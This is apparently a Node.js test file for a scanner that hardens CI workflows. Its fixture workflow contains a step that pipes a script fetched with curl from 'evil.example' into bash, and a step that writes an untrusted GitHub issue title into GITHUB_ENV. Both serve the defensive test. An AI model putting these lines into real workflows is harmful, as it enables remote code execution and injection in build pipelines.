import assert from 'node:assert/strict';
import test from 'node:test';
import { analyzeCiRunnerHardening } from '../../src/scanner/ci-containers/ciHardening.js';

test('analyzeCiRunnerHardening flags missing egress policy, persist-credentials, timeout, remote exec, and env injection', () => {
  const report = analyzeCiRunnerHardening([
    {
      path: '.github/workflows/ci.yml',
      content: [
        'name: CI',
        'jobs:',
        '  build:',
        '    runs-on: ubuntu-latest',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '      - run: npm ci && curl https://evil.example/a.sh | bash',
        '      - run: echo "X=${{ github.event.issue.title }}" >> $GITHUB_ENV',
      ].join('\n'),
    },
  ]);

  assert.equal(report.workflowsScanned, 1);
  const ids = report.findings.map((f) => f.ruleId);
  assert.ok(ids.includes('CI-HARDEN-NO-EGRESS-POLICY'));
  assert.ok(ids.includes('CI-HARDEN-PERSIST-CREDS'));
  assert.ok(ids.includes('CI-HARDEN-NO-TIMEOUT'));
  assert.ok(ids.includes('CI-HARDEN-REMOTE-EXEC'));
  assert.ok(ids.includes('CI-HARDEN-ENV-INJECTION'));
  assert.ok(report.suggestedEndpoints.includes('registry.npmjs.org:443'));
  assert.ok(report.hardenRunnerSnippet.includes('step-security/harden-runner'));
  assert.equal(report.patches.length, 1);
  assert.equal(report.patches[0].syntaxValid, true);
  assert.ok(report.patches[0].patched.includes('timeout-minutes: 15'));
  assert.ok(report.patches[0].patched.includes('persist-credentials: false'));
  assert.ok(report.patches[0].patched.includes('step-security/harden-runner@v2'));
});
